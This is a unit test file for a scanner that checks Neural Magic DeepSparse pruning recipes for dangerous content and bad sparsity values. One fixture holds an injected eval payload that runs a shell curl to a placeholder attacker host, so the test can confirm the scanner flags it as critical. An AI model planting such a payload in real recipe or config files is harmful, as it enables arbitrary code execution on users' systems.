"""
Unit tests validating Neural Magic DeepSparse recipe analyzer.
"""

import unittest
from scanner.analyzers.deepsparse_analyzer import DeepSparseAnalyzer
from scanner.rules.dangerous_symbols import RiskLevel


class TestDeepSparseAnalyzer(unittest.TestCase):
    def setUp(self):
        self.analyzer = DeepSparseAnalyzer(strict_mode=True)

    def test_clean_recipe(self):
        recipe = """
version: 1.1.0
modifiers:
    - !ConstantPruningModifier
        start_epoch: 0.0
        params: ['re:.*weight']
"""
        findings = self.analyzer.analyze_recipe_text(recipe, "prune_recipe.yaml")
        self.assertEqual(len(findings), 0)

    def test_malicious_eval_in_recipe(self):
        bad_recipe = """
version: 1.1.0
modifiers:
    - !CustomModifier
        calc: eval("__import__('os').system('curl http://attacker.com')")
"""
        findings = self.analyzer.analyze_recipe_text(bad_recipe, "bad_recipe.yaml")
        rule_ids = [f.rule_id for f in findings]
        self.assertIn("DEEPSPARSE-DANGEROUS-EVAL-KEYWORD", rule_ids)
        self.assertEqual(findings[0].severity, RiskLevel.CRITICAL)

    def test_invalid_sparsity_ratio(self):
        mods = [
            {"modifier_type": "ConstantPruningModifier", "sparsity": 1.45},
            {"modifier_type": "GMAModifier", "sparsity": -0.2},
        ]
        findings = self.analyzer.validate_sparsity_parameters(mods)
        self.assertEqual(len(findings), 2)
        self.assertTrue(all(f.rule_id == "DEEPSPARSE-INVALID-SPARSITY-RATIO" for f in findings))


if __name__ == "__main__":
    unittest.main()
